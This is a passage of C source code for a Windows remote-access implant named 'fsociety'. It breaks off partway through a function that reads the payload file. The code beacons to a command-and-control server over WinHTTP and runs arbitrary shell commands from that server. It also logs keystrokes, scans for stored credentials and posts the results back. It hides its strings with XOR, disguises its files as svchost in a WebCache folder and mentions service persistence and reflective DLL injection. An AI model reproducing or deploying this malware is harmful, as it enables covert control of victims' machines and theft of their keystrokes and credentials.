#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <limits.h>
#include <stdint.h>

#include "../include/keylog.h"
#include "../include/credscan.h"
#include "xor.h"
#include "modules/config/config.h"
#include "modules/fivenine/fivenine.h"
#include "modules/handoff/handoff.h"
#include "modules/injection/injection.h"
#include "modules/whiterose/whiterose.h"

#ifdef _MSC_VER
#pragma comment(lib, "winhttp.lib")
#endif

/*
 * C2 address embedded at build time from .env by scripts/build_payload.sh.
 * It is never written in the source: without .env at build time these macros
 * stay empty and the implant waits for a runtime configuration.
 */
#ifndef FS_C2_HOST_ENC
#define FS_C2_HOST_ENC ""
#endif
#ifndef FS_C2_PORT
#define FS_C2_PORT 0
#endif
#ifndef FS_TRAFFIC_KEY_ENC
#define FS_TRAFFIC_KEY_ENC ""
#endif

/** XOR key for the build-time-encoded C2 host (same as the string key). */
enum { FS_C2_XOR_KEY = 0x5A };

/** Internal server->agent command causing a clean reconnect. */
#define FS_RECONNECT_CMD "RECONNECT"

enum {
    FS_BEACON_INTERVAL_MS = 5000,
    FS_RECONNECT_DELAY_MS = 30000,
    FS_C2_ADDR_MAX = 64,
    FS_AGENT_ID_MAX = 32,
    FS_TRAFFIC_KEY_MAX = 64,
    FS_COMMAND_MAX = 2048,
    FS_OUTPUT_MAX = 65536,
    FS_RESULT_EXTRA = 128,
    FS_LINE_MAX = 1024,
    FS_STATUS_LINE_MAX = 512,
    FS_STATUS_PATH_MAX = MAX_PATH + 64,
    FS_LOADER_PATH_MAX = MAX_PATH + 64,
    FS_CONFIG_PATH_MAX = FS_LOADER_PATH_MAX * 2,
    FS_MESSAGE_MAX = 512,
    FS_C2_PORT_DEFAULT = 8080,
    FS_PORT_MAX = 65535,
    FS_BEACON_EXTRA = 8,
    FS_SHELLEXEC_MIN_SUCCESS = 32,
    FS_XOR_KEY = 0x42,
    FS_PAYLOAD_XOR_KEY = 0x5A,
    FS_KEYLOG_POLL_MS = 200,
    FS_KEYLOG_FLUSH_MS = 30000,
    FS_KEYLOG_CAP_MS = 900000
};

/*
 * Obfuscated strings (XOR 0x5A), decoded at runtime so clear path, verb, and
 * command strings never appear in the binary. Section-specific constants live
 * inside their own #ifdef block.
 */
#ifndef BUILD_DLL
static const unsigned char FS_STR_KEY[] = {0x5A};
static const unsigned char FS_E_SVC_PERSIST[13] = {0x77, 0x77, 0x29, 0x2C, 0x39, 0x77, 0x2A,
                                                   0x3F, 0x28, 0x29, 0x33, 0x29, 0x2E};
static const unsigned char FS_E_SVC_UNPERSIST[15] = {0x77, 0x77, 0x29, 0x2C, 0x39, 0x77,
                                                     0x2F, 0x34, 0x2A, 0x3F, 0x28, 0x29,
                                                     0x33, 0x29, 0x2E};
static const unsigned char FS_E_SVCHOST_EXE[11] = {0x29, 0x2C, 0x39, 0x32, 0x35, 0x29,
                                                   0x2E, 0x74, 0x3F, 0x22, 0x3F};
static const unsigned char FS_E_SVCHOST_DLL[11] = {0x29, 0x2C, 0x39, 0x32, 0x35, 0x29,
                                                   0x2E, 0x74, 0x3E, 0x36, 0x36};
static const unsigned char FS_E_SVC_STATUS[14] = {0x29, 0x2C, 0x39, 0x05, 0x29, 0x2E, 0x3B,
                                                  0x2E, 0x2F, 0x29, 0x74, 0x2E, 0x22, 0x2E};
static const unsigned char FS_E_WEBCACHE[26] = {0x17, 0x33, 0x39, 0x28, 0x35, 0x29, 0x35, 0x3C,
                                                0x2E, 0x06, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D,
                                                0x29, 0x06, 0x0D, 0x3F, 0x38, 0x19, 0x3B, 0x39,
                                                0x32, 0x3F};
static const unsigned char FS_E_KEYLOG_MODE[8] = {0x77, 0x77, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D};
static const unsigned char FS_E_MUTEX[9] = {0x3C, 0x29, 0x77, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D};

static bool fs_decode_str(char *out, size_t out_len, const unsigned char *encoded,
                          size_t encoded_len) {
    return wr_decode_string(out, out_len, encoded, encoded_len, FS_STR_KEY, sizeof(FS_STR_KEY));
}
#endif /* !BUILD_DLL */

/*
 * Shared C2 client context. The agent (DLL) and the user-session keylog helper
 * (EXE) each own one, so the helper posts its keystrokes over the same WinHTTP
 * client without duplicating the transport.
 */
typedef struct fs_agent_ctx_s {
    char dll_path[MAX_PATH];
    char dll_dir[MAX_PATH];
    char c2_addr[FS_C2_ADDR_MAX];
    int c2_port;
    char agent_id[FS_AGENT_ID_MAX];
    char traffic_key[FS_TRAFFIC_KEY_MAX];
    size_t traffic_key_len;
    HINTERNET http_session;
} fs_agent_ctx_s;

/*
 * Whether a command handler produced its own result over the wire (async) or
 * needs the agent to post @p output as the ack.
 */
typedef enum fs_command_result_e {
    FS_CMD_DONE = 0,
    FS_CMD_ASYNC = 1
} fs_command_result_e;

#ifdef BUILD_DLL

typedef struct fs_service_state_s {
    SERVICE_STATUS_HANDLE status_handle;
    HANDLE stop_event;
} fs_service_state_s;

typedef fs_command_result_e (*fs_command_handler)(fs_agent_ctx_s *ctx, char *output,
                                                  size_t output_len);

typedef struct fs_command_s {
    const unsigned char *encoded;
    size_t encoded_len;
    fs_command_handler handler;
} fs_command_s;
#endif

typedef struct fs_loader_paths_s {
    char current_exe[MAX_PATH];
    char hidden_exe[FS_LOADER_PATH_MAX];
    char hidden_dll[FS_LOADER_PATH_MAX];
    char folder[MAX_PATH];
    char enc_payload[MAX_PATH];
} fs_loader_paths_s;

/*
 * Documented exception (§11): the Windows loader and ServiceMain have no user
 * context before application code runs. The current module is retrieved via
 * __ImageBase, without a global variable.
 */
extern IMAGE_DOS_HEADER __ImageBase;

#ifdef BUILD_DLL
/* XOR-encoded commands; they never appear in clear text in the binary. */
static const unsigned char FS_CMD_KEYLOG[] = {'K' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'Y' ^ FS_XOR_KEY,
                                              'L' ^ FS_XOR_KEY, 'O' ^ FS_XOR_KEY, 'G' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_KEYLOGSTOP[] = {
    'K' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'Y' ^ FS_XOR_KEY, 'L' ^ FS_XOR_KEY, 'O' ^ FS_XOR_KEY,
    'G' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'T' ^ FS_XOR_KEY, 'O' ^ FS_XOR_KEY, 'P' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_SVC_PERSIST[] = {
    'S' ^ FS_XOR_KEY, 'V' ^ FS_XOR_KEY, 'C' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY,
    'P' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY,
    'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'T' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_SVC_UNPERSIST[] = {
    'S' ^ FS_XOR_KEY, 'V' ^ FS_XOR_KEY, 'C' ^ FS_XOR_KEY, '_' ^ FS_XOR_KEY, 'U' ^ FS_XOR_KEY,
    'N' ^ FS_XOR_KEY, 'P' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY,
    'I' ^ FS_XOR_KEY, 'S' ^ FS_XOR_KEY, 'T' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_CREDSCAN[] = {
    'C' ^ FS_XOR_KEY, 'R' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'D' ^ FS_XOR_KEY,
    'S' ^ FS_XOR_KEY, 'C' ^ FS_XOR_KEY, 'A' ^ FS_XOR_KEY, 'N' ^ FS_XOR_KEY};
static const unsigned char FS_CMD_KEYLOGDIE[] = {
    'K' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY, 'Y' ^ FS_XOR_KEY, 'L' ^ FS_XOR_KEY, 'O' ^ FS_XOR_KEY,
    'G' ^ FS_XOR_KEY, 'D' ^ FS_XOR_KEY, 'I' ^ FS_XOR_KEY, 'E' ^ FS_XOR_KEY};
#endif /* BUILD_DLL */

static bool fs_copy_string(char *dst, size_t dst_len, const char *src) {
    if (dst == NULL || dst_len == 0U || src == NULL) {
        return false;
    }

    const int written = snprintf(dst, dst_len, "%s", src);
    return written >= 0 && (size_t)written < dst_len;
}

#ifndef BUILD_DLL
static bool fs_join_path(char *out, size_t out_len, const char *dir, const char *name) {
    if (out == NULL || out_len == 0U || dir == NULL || name == NULL) {
        return false;
    }

    const int written = snprintf(out, out_len, "%s\\%s", dir, name);
    return written >= 0 && (size_t)written < out_len;
}
#endif /* !BUILD_DLL */

static bool fs_get_dir(char *out, size_t out_len, const char *path) {
    if (!fs_copy_string(out, out_len, path)) {
        return false;
    }

    char *last_slash = strrchr(out, '\\');
    if (last_slash == NULL) {
        return false;
    }

    *last_slash = '\0';
    return true;
}

/* Decode the XOR-obfuscated C2 host embedded at build time (key FS_C2_XOR_KEY). */
static bool fs_c2_host_decode(char *out, size_t out_len) {
    const size_t len = strlen(FS_C2_HOST_ENC);
    if (len + 1U > out_len) {
        return false;
    }
    for (size_t i = 0U; i < len; i++) {
        out[i] = (char)(FS_C2_HOST_ENC[i] ^ (char)FS_C2_XOR_KEY);
    }
    out[len] = '\0';
    return true;
}

/* Decode the XOR-obfuscated traffic key; empty means encryption is off. */
static bool fs_traffic_key_decode(char *out, size_t out_len) {
    const size_t len = strlen(FS_TRAFFIC_KEY_ENC);
    if (len == 0U) {
        out[0] = '\0';
        return true;
    }
    if (len + 1U > out_len) {
        return false;
    }
    for (size_t i = 0U; i < len; i++) {
        out[i] = (char)(FS_TRAFFIC_KEY_ENC[i] ^ (char)FS_C2_XOR_KEY);
    }
    out[len] = '\0';
    return true;
}

static bool fs_agent_load_config(fs_agent_ctx_s *ctx) {
    if (ctx == NULL) {
        return false;
    }

    if (config_load_any(ctx->dll_dir, ctx->c2_addr, sizeof(ctx->c2_addr), &ctx->c2_port) ==
        CONFIG_OK) {
        return true;
    }

    if (FS_C2_HOST_ENC[0] != '\0') {
        char host[FS_C2_ADDR_MAX] = {0};
        if (!fs_c2_host_decode(host, sizeof(host)) ||
            !fs_copy_string(ctx->c2_addr, sizeof(ctx->c2_addr), host)) {
            return false;
        }
        ctx->c2_port =
            (FS_C2_PORT > 0 && FS_C2_PORT <= FS_PORT_MAX) ? FS_C2_PORT : FS_C2_PORT_DEFAULT;
        return true;
    }

    return false;
}

/* FNV-1a 32-bit hash; stable across processes so every component of the same
 * machine derives the same agent id. */
static const uint32_t FS_FNV1A_OFFSET = 2166136261U;
static const uint32_t FS_FNV1A_PRIME = 16777619U;

static uint32_t fs_fnv1a(const char *text) {
    uint32_t hash = FS_FNV1A_OFFSET;
    for (; *text != '\0'; text++) {
        const uint32_t byte = (uint32_t)(uint8_t)*text;
        hash ^= byte;
        hash *= FS_FNV1A_PRIME;
    }
    return hash;
}

/* Build a deterministic agent id from the machine name. The SYSTEM agent and
 * the user-session helper share one id, so the helper's direct /result posts
 * land in the slot the operator is watching. */
static bool fs_agent_id_build(char *out, size_t out_len) {
    char computer[FS_C2_ADDR_MAX] = {0};
    DWORD size = (DWORD)sizeof(computer);
    if (!GetComputerNameA(computer, &size)) {
        return false;
    }
    const uint32_t hash = fs_fnv1a(computer);
    const int written = snprintf(out, out_len, "agent-%08lX", (unsigned long)hash);
    return written >= 0 && (size_t)written < out_len;
}

/** WinHTTP user agent: a neutral browser string blends better than the tool name. */
#define FS_HTTP_USER_AGENT L"Mozilla/5.0"

/* Open the WinHTTP session used for all C2 requests. */
static bool fs_http_open(fs_agent_ctx_s *ctx) {
    ctx->http_session = WinHttpOpen(FS_HTTP_USER_AGENT, WINHTTP_ACCESS_TYPE_NO_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    return ctx->http_session != NULL;
}

/* Read the full WinHTTP response body into resp. */
static size_t fs_http_read_body(HINTERNET request, char *resp, size_t resp_cap) {
    size_t used = 0U;
    DWORD available = 0U;
    while (WinHttpQueryDataAvailable(request, &available) && available > 0U) {
        if (used + (size_t)available + 1U > resp_cap) {
            break;
        }
        DWORD read = 0U;
        if (!WinHttpReadData(request, resp + used, available, &read) || read == 0U) {
            break;
        }
        used += (size_t)read;
    }
    return used;
}

/* Send one HTTP POST request with an XOR-encrypted body and read the reply. */
static bool fs_http_post(fs_agent_ctx_s *ctx, const wchar_t *path,
                         const char *body, size_t body_len,
                         char *resp, size_t resp_cap, size_t *resp_len) {
    wchar_t host_w[FS_C2_ADDR_MAX] = {0};
    (void)MultiByteToWideChar(CP_UTF8, 0, ctx->c2_addr, -1, host_w, FS_C2_ADDR_MAX);

    HINTERNET connect = WinHttpConnect(ctx->http_session, host_w,
                                       (INTERNET_PORT)ctx->c2_port, 0);
    if (connect == NULL) {
        return false;
    }

    HINTERNET request = WinHttpOpenRequest(connect, L"POST", path, NULL,
                                           WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (request == NULL) {
        WinHttpCloseHandle(connect);
        return false;
    }

    char enc[FS_OUTPUT_MAX] = {0};
    if (body_len > 0U) {
        if (body_len >= sizeof(enc)) {
            WinHttpCloseHandle(request);
            WinHttpCloseHandle(connect);
            return false;
        }
        memcpy(enc, body, body_len);
        if (ctx->traffic_key_len > 0U) {
            (void)xor_transform((const uint8_t *)enc, (uint8_t *)enc, body_len,
                                (const uint8_t *)ctx->traffic_key, ctx->traffic_key_len);
        }
    }

    const DWORD enc_len = (DWORD)body_len;
    const LPVOID body_ptr = body_len > 0U ? (LPVOID)enc : NULL;
    if (!WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            body_ptr, enc_len, enc_len, 0) ||
        !WinHttpReceiveResponse(request, NULL)) {
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connect);
        return false;
    }

    const size_t used = fs_http_read_body(request, resp, resp_cap);

    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connect);

    if (ctx->traffic_key_len > 0U && used > 0U) {
        (void)xor_transform((const uint8_t *)resp, (uint8_t *)resp, used,
                            (const uint8_t *)ctx->traffic_key, ctx->traffic_key_len);
    }
    resp[used] = '\0';
    if (resp_len != NULL) {
        *resp_len = used;
    }
    return true;
}

#ifndef BUILD_DLL
/*
 * Initialize a shared client context for the keylog helper: load the C2 config
 * from @p dir, derive the shared agent id, decode the traffic key, and open the
 * WinHTTP session. The agent uses the same pieces through fs_agent_init().
 */
static bool fs_http_client_init(fs_agent_ctx_s *ctx, const char *dir) {
    if (ctx == NULL || dir == NULL || dir[0] == '\0') {
        return false;
    }

    memset(ctx, 0, sizeof(*ctx));
    if (!fs_copy_string(ctx->dll_dir, sizeof(ctx->dll_dir), dir)) {
        return false;
    }
    if (!fs_agent_id_build(ctx->agent_id, sizeof(ctx->agent_id))) {
        return false;
    }
    (void)fs_agent_load_config(ctx);
    if (ctx->c2_addr[0] == '\0') {
        return false;
    }
    if (!fs_traffic_key_decode(ctx->traffic_key, sizeof(ctx->traffic_key))) {
        return false;
    }
    ctx->traffic_key_len = strlen(ctx->traffic_key);
    return fs_http_open(ctx);
}
#endif /* !BUILD_DLL */

#ifdef BUILD_DLL

static bool fs_command_matches(const char *command, const unsigned char *encoded,
                               size_t encoded_len) {
    if (command == NULL || encoded == NULL || encoded_len == 0U ||
        encoded_len >= (size_t)FS_COMMAND_MAX) {
        return false;
    }

    char decoded[FS_COMMAND_MAX] = {0};
    memcpy(decoded, encoded, encoded_len);
    wr_xor_copy(decoded, decoded, encoded_len, (unsigned char)FS_XOR_KEY);

    if (strncmp(command, decoded, encoded_len) != 0) {
        return false;
    }

    return command[encoded_len] == '\0' || command[encoded_len] == ' ';
}

static HMODULE fs_current_module(void) {
    return (HMODULE)&__ImageBase;
}

static bool fs_get_dll_path(char *out, size_t out_len) {
    if (out == NULL || out_len == 0U || out_len > (size_t)MAXDWORD) {
        return false;
    }

    const DWORD written =
        GetModuleFileNameA(fs_current_module(), out, (DWORD)out_len);
    return written != 0U && (size_t)written < out_len;
}

static bool fs_agent_init(fs_agent_ctx_s *ctx) {
    if (ctx == NULL) {
        return false;
    }

    memset(ctx, 0, sizeof(*ctx));

    /*
     * When the DLL is reflectively mapped there is no on-disk image, so
     * GetModuleFileNameA has no entry for it and returns zero. Continue with
     * an empty path: config loading falls back to the embedded C2 host.
     */
    (void)fs_get_dll_path(ctx->dll_path, sizeof(ctx->dll_path));
    if (ctx->dll_path[0] != '\0') {
        (void)fs_get_dir(ctx->dll_dir, sizeof(ctx->dll_dir), ctx->dll_path);
    }

    if (!fs_agent_id_build(ctx->agent_id, sizeof(ctx->agent_id))) {
        return false;
    }

    (void)fs_agent_load_config(ctx);

    if (!fs_traffic_key_decode(ctx->traffic_key, sizeof(ctx->traffic_key))) {
        return false;
    }
    ctx->traffic_key_len = strlen(ctx->traffic_key);
    return true;
}

/*
 * Persistence is installed by the elevated loader (fs_loader_run), not from
 * the injected agent: the runas/UAC elevation path blocks from a reflectively
 * mapped thread (#9). These commands only report that fact and return at once.
 * The guidance text is XOR-encoded so "fsociety.exe"/"persist" stay out of the
 * clear in the binary.
 */
static const unsigned char FS_MSG_KEY[] = {0x5A};
static const unsigned char FS_MSG_SVC_PERSIST[68] = {
    0x01, 0x3C, 0x33, 0x2C, 0x3F, 0x34, 0x33, 0x34,
    0x3F, 0x07, 0x7A, 0x29, 0x2C, 0x39, 0x05, 0x33,
    0x34, 0x29, 0x2E, 0x3B, 0x36, 0x36, 0x7A, 0x28,
    0x39, 0x67, 0x77, 0x6B, 0x7A, 0x72, 0x28, 0x2F,
    0x34, 0x7A, 0x3C, 0x29, 0x35, 0x39, 0x33, 0x3F,
    0x2E, 0x23, 0x74, 0x3F, 0x22, 0x3F, 0x7A, 0x3F,
    0x36, 0x3F, 0x2C, 0x3B, 0x2E, 0x3F, 0x3E, 0x7A,
    0x2E, 0x35, 0x7A, 0x2A, 0x3F, 0x28, 0x29, 0x33,
    0x29, 0x2E, 0x73, 0x50
};
static const unsigned char FS_MSG_SVC_UNPERSIST[62] = {
    0x01, 0x3C, 0x33, 0x2C, 0x3F, 0x34, 0x33, 0x34,
    0x3F, 0x07, 0x7A, 0x29, 0x2C, 0x39, 0x05, 0x2F,
    0x34, 0x33, 0x34, 0x29, 0x2E, 0x3B, 0x36, 0x36,
    0x7A, 0x28, 0x39, 0x67, 0x77, 0x6B, 0x7A, 0x72,
    0x28, 0x2F, 0x34, 0x7A, 0x77, 0x77, 0x29, 0x2C,
    0x39, 0x77, 0x2F, 0x34, 0x2A, 0x3F, 0x28, 0x29,
    0x33, 0x29, 0x2E, 0x7A, 0x3F, 0x36, 0x3F, 0x2C,
    0x3B, 0x2E, 0x3F, 0x3E, 0x73, 0x50
};
static const unsigned char FS_MSG_KEYLOG_NO_HELPER[28] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x32, 0x3F, 0x36,
    0x2A, 0x3F, 0x28, 0x7A, 0x2F, 0x34, 0x3B, 0x2C, 0x3B, 0x33, 0x36, 0x3B,
    0x38, 0x36, 0x3F, 0x07
};
static const unsigned char FS_MSG_KEYLOG_REMOVED[24] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x32, 0x3F, 0x36,
    0x2A, 0x3F, 0x28, 0x7A, 0x28, 0x3F, 0x37, 0x35, 0x2C, 0x3F, 0x3E, 0x07
};

static fs_command_result_e fs_cmd_svc_persist(fs_agent_ctx_s *ctx, char *output,
                                              size_t output_len) {
    (void)ctx;
    (void)wr_decode_string(output, output_len, FS_MSG_SVC_PERSIST,
                           sizeof(FS_MSG_SVC_PERSIST), FS_MSG_KEY, sizeof(FS_MSG_KEY));
    return FS_CMD_DONE;
}

static fs_command_result_e fs_cmd_svc_unpersist(fs_agent_ctx_s *ctx, char *output,
                                                size_t output_len) {
    (void)ctx;
    (void)wr_decode_string(output, output_len, FS_MSG_SVC_UNPERSIST,
                           sizeof(FS_MSG_SVC_UNPERSIST), FS_MSG_KEY, sizeof(FS_MSG_KEY));
    return FS_CMD_DONE;
}

static fs_command_result_e fs_cmd_keylog(fs_agent_ctx_s *ctx, char *output,
                                         size_t output_len) {
    /* Interactive agent: capture locally and post the result synchronously. */
    if (injection_is_active_session()) {
        if (keylog_is_active()) {
            (void)keylog_get(output, output_len);
        } else {
            (void)snprintf(output, output_len, "%s", keylog_start());
        }
        return FS_CMD_DONE;
    }

    /* Session 0: signal the helper; it posts its keystrokes directly. */
    if (ctx == NULL || ctx->dll_dir[0] == '\0') {
        (void)wr_decode_string(output, output_len, FS_MSG_KEYLOG_NO_HELPER,
                               sizeof(FS_MSG_KEYLOG_NO_HELPER), FS_MSG_KEY, sizeof(FS_MSG_KEY));
        return FS_CMD_DONE;
    }
    handoff_signal_clear(ctx->dll_dir, HANDOFF_SIG_STOP);
    (void)handoff_signal(ctx->dll_dir, HANDOFF_SIG_START);
    output[0] = '\0';
    return FS_CMD_ASYNC;
}

static fs_command_result_e fs_cmd_keylog_stop(fs_agent_ctx_s *ctx, char *output,
                                              size_t output_len) {
    if (injection_is_active_session()) {
        (void)keylog_stop(output, output_len);
        return FS_CMD_DONE;
    }

    if (ctx == NULL || ctx->dll_dir[0] == '\0') {
        (void)wr_decode_string(output, output_len, FS_MSG_KEYLOG_NO_HELPER,
                               sizeof(FS_MSG_KEYLOG_NO_HELPER), FS_MSG_KEY, sizeof(FS_MSG_KEY));
        return FS_CMD_DONE;
    }

    (void)handoff_signal(ctx->dll_dir, HANDOFF_SIG_STOP);
    output[0] = '\0';
    return FS_CMD_ASYNC;
}

static fs_command_result_e fs_cmd_keylog_die(fs_agent_ctx_s *ctx, char *output,
                                             size_t output_len) {
    if (ctx == NULL || ctx->dll_dir[0] == '\0') {
        (void)wr_decode_string(output, output_len, FS_MSG_KEYLOG_NO_HELPER,
                               sizeof(FS_MSG_KEYLOG_NO_HELPER), FS_MSG_KEY, sizeof(FS_MSG_KEY));
        return FS_CMD_DONE;
    }
    (void)handoff_signal(ctx->dll_dir, HANDOFF_SIG_DIE);
    (void)wr_decode_string(output, output_len, FS_MSG_KEYLOG_REMOVED,
                           sizeof(FS_MSG_KEYLOG_REMOVED), FS_MSG_KEY, sizeof(FS_MSG_KEY));
    return FS_CMD_DONE;
}

static fs_command_result_e fs_cmd_credscan(fs_agent_ctx_s *ctx, char *output,
                                           size_t output_len) {
    (void)ctx;
    if (scan_credentials(output, output_len) != 0) {
        (void)snprintf(output, output_len, "[credscan failed]");
    }
    return FS_CMD_DONE;
}

static fs_command_result_e fs_cmd_shell(fs_agent_ctx_s *ctx, const char *command, char *output,
                                        size_t output_len) {
    (void)ctx;
    if (command == NULL || output == NULL || output_len == 0U) {
        return FS_CMD_DONE;
    }

    FILE *pipe = _popen(command, "r");
    if (pipe == NULL) {
        (void)snprintf(output, output_len, "[!] Execution error\n");
        return FS_CMD_DONE;
    }

    char line[FS_LINE_MAX] = {0};
    size_t used = 0U;
    while (fgets(line, sizeof(line), pipe) != NULL) {
        const size_t line_len = strlen(line);
        if (used + line_len < output_len - 1U) {
            memcpy(output + used, line, line_len);
            used += line_len;
            output[used] = '\0';
        }
    }

    (void)_pclose(pipe);
    return FS_CMD_DONE;
}

static fs_command_result_e fs_dispatch_command(fs_agent_ctx_s *ctx, const char *command,
                                               char *output, size_t output_len) {
    static const fs_command_s commands[] = {
        {FS_CMD_KEYLOG, sizeof(FS_CMD_KEYLOG), fs_cmd_keylog},
        {FS_CMD_KEYLOGSTOP, sizeof(FS_CMD_KEYLOGSTOP), fs_cmd_keylog_stop},
        {FS_CMD_KEYLOGDIE, sizeof(FS_CMD_KEYLOGDIE), fs_cmd_keylog_die},
        {FS_CMD_SVC_PERSIST, sizeof(FS_CMD_SVC_PERSIST), fs_cmd_svc_persist},
        {FS_CMD_SVC_UNPERSIST, sizeof(FS_CMD_SVC_UNPERSIST), fs_cmd_svc_unpersist},
        {FS_CMD_CREDSCAN, sizeof(FS_CMD_CREDSCAN), fs_cmd_credscan},
    };

    for (size_t i = 0U; i < sizeof(commands) / sizeof(commands[0]); i++) {
        if (fs_command_matches(command, commands[i].encoded, commands[i].encoded_len)) {
            return commands[i].handler(ctx, output, output_len);
        }
    }

    return fs_cmd_shell(ctx, command, output, output_len);
}

static bool fs_agent_session(fs_agent_ctx_s *ctx) {
    char command[FS_COMMAND_MAX] = {0};
    char output[FS_OUTPUT_MAX] = {0};
    char result[FS_OUTPUT_MAX + FS_RESULT_EXTRA] = {0};

    for (;;) {
        if (!fs_http_post(ctx, L"/beacon", ctx->agent_id, strlen(ctx->agent_id),
                          command, sizeof(command), NULL)) {
            return false;
        }

        if (strcmp(command, "NONE") == 0) {
            Sleep((DWORD)FS_BEACON_INTERVAL_MS);
            continue;
        }

        /* Server-requested reconnect: back off and poll again. */
        if (strcmp(command, FS_RECONNECT_CMD) == 0) {
            return false;
        }

        memset(output, 0, sizeof(output));
        const fs_command_result_e cmd_result =
            fs_dispatch_command(ctx, command, output, sizeof(output));

        /* Async commands (session-0 keylog) post their own result; skip the
         * ack so the helper's direct /result post is what the operator sees. */
        if (cmd_result == FS_CMD_ASYNC) {
            Sleep((DWORD)FS_BEACON_INTERVAL_MS);
            continue;
        }

        memset(result, 0, sizeof(result));
        const int result_len =
            snprintf(result, sizeof(result), "%s %s", ctx->agent_id, output);
        if (result_len < 0 || (size_t)result_len >= sizeof(result)) {
            return false;
        }

        /* Reuse the command buffer for the ack; it is repopulated next beacon. */
        (void)fs_http_post(ctx, L"/result", result, (size_t)result_len,
                           command, sizeof(command), NULL);

        Sleep((DWORD)FS_BEACON_INTERVAL_MS);
    }
}

static DWORD WINAPI fs_agent_run(LPVOID parameter) {
    (void)parameter;

    fs_agent_ctx_s ctx = {0};
    if (!fs_agent_init(&ctx)) {
        return 1U;
    }
    if (!fs_http_open(&ctx)) {
        return 1U;
    }

    for (;;) {
        if (ctx.c2_addr[0] == '\0' && !fs_agent_load_config(&ctx)) {
            Sleep((DWORD)FS_RECONNECT_DELAY_MS);
            continue;
        }

        if (!fs_agent_session(&ctx)) {
            Sleep((DWORD)FS_RECONNECT_DELAY_MS);
        }
    }
}

#endif /* BUILD_DLL */

#ifndef BUILD_DLL
static const unsigned char FS_E_DOT_ENC[4] = {0x74, 0x3F, 0x34, 0x39};

static void fs_show_error(const char *message) {
    if (message != NULL) {
        (void)MessageBoxA(NULL, message, "fsociety", MB_OK | MB_ICONERROR);
    }
}

static void fs_hide_console(void) {
    HWND console = GetConsoleWindow();
    if (console != NULL) {
        (void)ShowWindow(console, SW_HIDE);
    }
}

static bool fs_replace_extension(char *path, size_t path_len, const char *extension) {
    if (path == NULL || extension == NULL || path_len == 0U) {
        return false;
    }

    char *last_slash = strrchr(path, '\\');
    char *last_dot = strrchr(path, '.');
    size_t base_len = strlen(path);
    if (last_dot != NULL && (last_slash == NULL || last_dot > last_slash)) {
        base_len = (size_t)(last_dot - path);
    }

    const size_t extension_len = strlen(extension);
    if (base_len + extension_len + 1U > path_len) {
        return false;
    }

    memcpy(path + base_len, extension, extension_len + 1U);
    return true;
}

static bool fs_loader_paths_build(fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return false;
    }

    memset(paths, 0, sizeof(*paths));

    const DWORD written =
        GetModuleFileNameA(NULL, paths->current_exe,
                                           (DWORD)sizeof(paths->current_exe));
    if (written == 0U || (size_t)written >= sizeof(paths->current_exe)) {
        return false;
    }

    char local_appdata[MAX_PATH] = {0};
    if (GetEnvironmentVariableA("LOCALAPPDATA", local_appdata, (DWORD)sizeof(local_appdata)) ==
        0U) {
        return false;
    }

    char webcache[32] = {0};
    char exe_name[16] = {0};
    char dll_name[16] = {0};
    if (!fs_decode_str(webcache, sizeof(webcache), FS_E_WEBCACHE, sizeof(FS_E_WEBCACHE)) ||
        !fs_decode_str(exe_name, sizeof(exe_name), FS_E_SVCHOST_EXE, sizeof(FS_E_SVCHOST_EXE)) ||
        !fs_decode_str(dll_name, sizeof(dll_name), FS_E_SVCHOST_DLL, sizeof(FS_E_SVCHOST_DLL))) {
        return false;
    }

    const int exe_written = snprintf(paths->hidden_exe, sizeof(paths->hidden_exe), "%s\\%s\\%s",
                                     local_appdata, webcache, exe_name);
    const int dll_written = snprintf(paths->hidden_dll, sizeof(paths->hidden_dll), "%s\\%s\\%s",
                                     local_appdata, webcache, dll_name);
    if (exe_written < 0 || (size_t)exe_written >= sizeof(paths->hidden_exe) || dll_written < 0 ||
        (size_t)dll_written >= sizeof(paths->hidden_dll)) {
        return false;
    }

    if (!fs_get_dir(paths->folder, sizeof(paths->folder), paths->hidden_exe)) {
        return false;
    }
    if (!fs_copy_string(paths->enc_payload, sizeof(paths->enc_payload), paths->current_exe)) {
        return false;
    }

    char dot_enc[8] = {0};
    (void)fs_decode_str(dot_enc, sizeof(dot_enc), FS_E_DOT_ENC, sizeof(FS_E_DOT_ENC));
    return fs_replace_extension(paths->enc_payload, sizeof(paths->enc_payload), dot_enc);
}

static bool fs_loader_read_payload(const char *path, BYTE **data_out, DWORD *size_out) {
    if (path == NULL || data_out == NULL || size_out == NULL) {
        return false;
    }

    HANDLE file = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                                            OPEN_EXISTING, 0, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return false;
    }

    const DWORD size = GetFileSize(file, NULL);
    if (size == INVALID_FILE_SIZE || size == 0U) {
        CloseHandle(file);
        return false;
